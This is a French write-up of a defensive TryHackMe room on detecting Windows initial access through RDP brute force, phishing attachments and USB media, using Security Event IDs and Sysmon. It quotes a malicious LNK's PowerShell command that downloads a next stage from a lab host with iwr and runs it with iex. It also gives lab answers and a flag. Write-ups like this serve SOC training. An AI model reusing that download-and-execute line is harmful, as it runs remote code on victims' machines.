# Windows Threat Detection 1 — Windows Security Monitoring (TryHackMe)

**Catégorie :** Blue Team / SOC / Windows Security Monitoring  
**Date de complétion :** 08/12/2026  
**Lien :** https://tryhackme.com/room/windowsthreatdetection1  
**Parcours :** [SOC Level 1](https://tryhackme.com/path/outline/soclevel1)

---

## 🎯 Objectif de la room

Cette room se concentre sur la **phase la plus critique de la kill chain** : l'**Initial Access**. L'idée directrice est simple — si l'on rate l'accès initial, tout ce qui suit (persistance, mouvement latéral, exfiltration) devient beaucoup plus difficile à arrêter. À travers trois scénarios concrets (RDP exposé, pièces jointes de phishing, média amovible infecté), la room apprend à **détecter chaque vecteur** en combinant les **journaux de sécurité Windows** (Event IDs 4624/4625) et la **télémétrie Sysmon** (processus, fichiers, DNS).

---

## 🧠 Ce que j'ai appris

### Les deux grandes catégories d'Initial Access

La room structure l'accès initial en deux familles distinctes[reference:1] :

| Catégorie | Mécanisme | Vecteurs typiques |
|---|---|---|
| **Services exposés** | Le service est directement joignable depuis Internet | RDP, SMTP, HTTP — des bots scannent le port 24/7 et testent des identifiants faibles ou des vulnérabilités connues |
| **Attaques pilotées par l'utilisateur** | L'attaquant a besoin de l'action humaine | Pièces jointes malveillantes, liens de phishing, médias amovibles « trouvés » |

**Mapping MITRE ATT&CK retenu** : l'exploitation d'un service exposé (comme un serveur mail vulnérable) correspond à **T1190 — Exploit Public-Facing Application**[reference:2].

### Détection de l'accès initial via RDP

L'exposé de RDP est un vecteur majeur, souvent qualifié de « Ransomware Deployment Protocol » par les défenseurs[reference:3]. La détection repose sur deux Event IDs du journal **Security** :

| Event ID | Signification | Ce qu'on y cherche |
|---|---|---|
| **4625** | Échec de connexion | Le compte le plus **activement brute-forcé** (rafale d'échecs depuis la même source) |
| **4624** | Connexion réussie | Le **Logon Type 10** (Interactive Remote) confirme une session RDP ouverte |

**Démarche appliquée dans le scénario** :
1. Filtrer `4625` → identifier le compte ciblé : **Administrator**.
2. Basculer sur `4624` → repérer l'événement avec **Logon Type 10**.
3. Lire `Network Information → Source Network Address` → IP de l'attaquant : **`203.205.34.107`**.
4. Pour obtenir le **vrai nom de la machine attaquante**, le champ `Workstation Name` du 4624 peut être trompeur (il reflète parfois le nom local). La méthode fiable consiste à **pivoter vers Sysmon** : récupérer le **Logon ID** du 4624, puis chercher dans **Sysmon Event ID 1** (création de processus) les commandes exécutées via cette session — le `ParentImage` ou les chemins révèlent le hostname réel : **`DESKTOP-QNBC4UU`**[reference:4].

### Analyse des pièces jointes de phishing

La room présente **trois cas** de pièces jointes, chacun illustrant une technique d'obfuscation différente :

**Cas 1 — Extension exécutable déguisée**  
Le fichier `www.skype.com` est en réalité une **application MS-DOS** (extension `.com`), pas un lien web. L'utilisateur qui double-clique exécute du code. Flag obtenu : `THM{misleading_extension}`[reference:6].

**Cas 2 — Raccourci (LNK) malveillant**  
Le `.lnk` cache dans sa propriété **Target** une commande PowerShell :
"powershell -c "iwr http://wp16.hqywlqpa.thm:8000/cgi-bin/f -UseBasicParsing).Content | iex"

La chaîne `iwr` (Invoke-WebRequest) télécharge le **prochain stage** depuis **`http://wp16.hqywlqpa.thm:8000/cgi-bin/f`**, puis `iex` (Invoke-Expression) l'exécute en mémoire. La leçon : **un raccourci peut lancer PowerShell sans jamais nommer le `.lnk` dans l'arbre de processus**.

**Cas 3 — Double extension**  
Le fichier `best-cat.jpg.exe` combine une extension visuelle (`.jpg`) et une extension exécutable (`.exe`). Si les extensions sont masquées par Windows, l'utilisateur voit `best-cat.jpg` et croit à une image.

### Suivi de l'infection dans Sysmon

Une fois la pièce jointe exécutée, **Sysmon** permet de reconstituer toute la chaîne. La room suit un enchaînement d'Event IDs :

| Event ID Sysmon | Ce qu'il capture | Résultat dans le scénario |
|---|---|---|
| **11** (FileCreate) | Création de fichier | Edge télécharge `C:\Users\Administrator\Downloads\top-cats.zip:Zone.Identifier` — le suffixe `:Zone.Identifier` est la **Mark of the Web** appliquée par le navigateur |
| **11** (FileCreate) | Extraction | `explorer.exe` extrait le contenu du ZIP et crée `best-cat.jpg.exe` dans le dossier de destination |
| **1** (ProcessCreate) | Lancement de processus | Le `.exe` est exécuté, avec `explorer.exe` comme `ParentImage` — le `ProcessId` et le `ProcessGuid` sont notés pour la corrélation |
| **22** (DNS Query) | Requête DNS | Le processus exécuté tente de résoudre un domaine. `QueryStatus` indique un **échec** et `QueryResults` est vide — la connexion C2 **n'a pas abouti**, mais la **tentative** est bien documentée |

**Point clé** : Sysmon permet de prouver **l'intention** (tentative de résolution DNS) même quand la connexion échoue. C'est un avantage majeur sur les logs réseau purs, qui n'auraient rien vu sans résolution réussie.

### La spécificité du média amovible infecté

La room évoque également un troisième vecteur : un **périphérique USB infecté**. La détection repose sur Sysmon (Event ID 1 pour le processus lancé depuis le média, Event ID 11 pour les fichiers créés) et sur la corrélation avec les journaux de montage de volume. L'idée défensive : **surveiller les exécutions depuis des chemins amovibles** (`E:\`, `F:\`) est un signal fort, car les applications légitimes ne s'exécutent généralement pas depuis un USB.

---

## 🛠️ Ce que j'ai manipulé

L'ensemble des investigations a été mené dans **Event Viewer** sur la machine Windows fournie par la room, avec les artefacts situés dans `C:\Users\Administrator\Desktop\Practice\`.

- **Scénario RDP** (`RDP-Security.evtx`) :
  - Filtre `4625` → compte le plus ciblé : **Administrator**.
  - Filtre `4624` + `Logon Type 10` → IP source de l'attaquant : **`203.205.34.107`**.
  - Pivot vers Sysmon avec le **Logon ID** du 4624 → identification du **vrai hostname** de l'attaquant : **`DESKTOP-QNBC4UU`**[reference:11].
- **Phishing Case 1** : exécution du fichier `www.skype.com` (en réalité une application MS-DOS) → flag `THM{misleading_extension}`.
- **Phishing Case 2** : inspection des **propriétés** du raccourci `.lnk` (sans l'exécuter) → extraction de l'URL de téléchargement dans le champ **Target** : `http://wp16.hqywlqpa.thm:8000/cgi-bin/f`.
- **Phishing Case 3** : identification du fichier **`best-cat.jpg.exe`** — double extension, avec activation de l'affichage des extensions (`View → File name extensions`).
- **Suivi Sysmon** (`Phishing-Sysmon.evtx`, 48 événements) :
  - **Event ID 11** → téléchargement par Edge : `C:\Users\Administrator\Downloads\top-cats.zip` (avec le flux `:Zone.Identifier`).
  - **Event ID 11** → extraction par Explorer : création de `best-cat.jpg.exe` dans le dossier de destination.
  - **Event ID 1** → exécution du `.exe`, avec `explorer.exe` comme parent.
  - **Event ID 22** → tentative de résolution DNS avec **échec** (`QueryStatus` en erreur, `QueryResults` vide).

---

## 📌 Ce que ça m'apporte pour un SOC

- **Réflexe « quel log pour quel vecteur ? »** : face à un accès initial suspect, je sais immédiatement **quelle source ouvrir** — `4625`/`4624` pour RDP, propriétés du fichier pour un LNK, Sysmon `11 → 1 → 22` pour une pièce jointe exécutée.
- **Corrélation multi-journaux** : je maîtrise le **pivot Security → Sysmon** via le **Logon ID**. C'est la technique qui permet de passer d'une session RDP à la **machine réelle** de l'attaquant, même quand le champ `Workstation Name` est trompeur.
- **Analyse statique de pièce jointe** : je sais inspecter un **raccourci sans l'exécuter** (propriétés → Target), repérer une **double extension**, et reconnaître une extension `.com` comme un exécutable. Ce sont des gestes simples qui évitent l'infection et documentent l'IOC.
- **Lecture de la chaîne d'infection dans Sysmon** : je peux suivre une pièce jointe de bout en bout — **téléchargement (11) → extraction (11) → exécution (1) → tentative C2 (22)** — et prouver **l'intention** malveillante même quand la connexion échoue.
- **Compréhension des limites des logs natifs** : je sais que `4624` seul ne donne pas toujours le vrai hostname distant, et que Sysmon est indispensable pour combler les angles morts (ligne de commande, hashes, DNS).
- **Valeur pour un employeur** : cette room démontre que je sais **détecter l'accès initial** sur Windows avec les outils natifs du SOC (Event Viewer, Sysmon), sans dépendre d'un EDR propriétaire. C'est exactement la compétence attendue d'un analyste N1/N2 qui doit qualifier une alerte de connexion RDP suspecte ou une pièce jointe signalée par un utilisateur.

---

## ✅ Statut

- [x] Room terminée
- [x] Write-up publié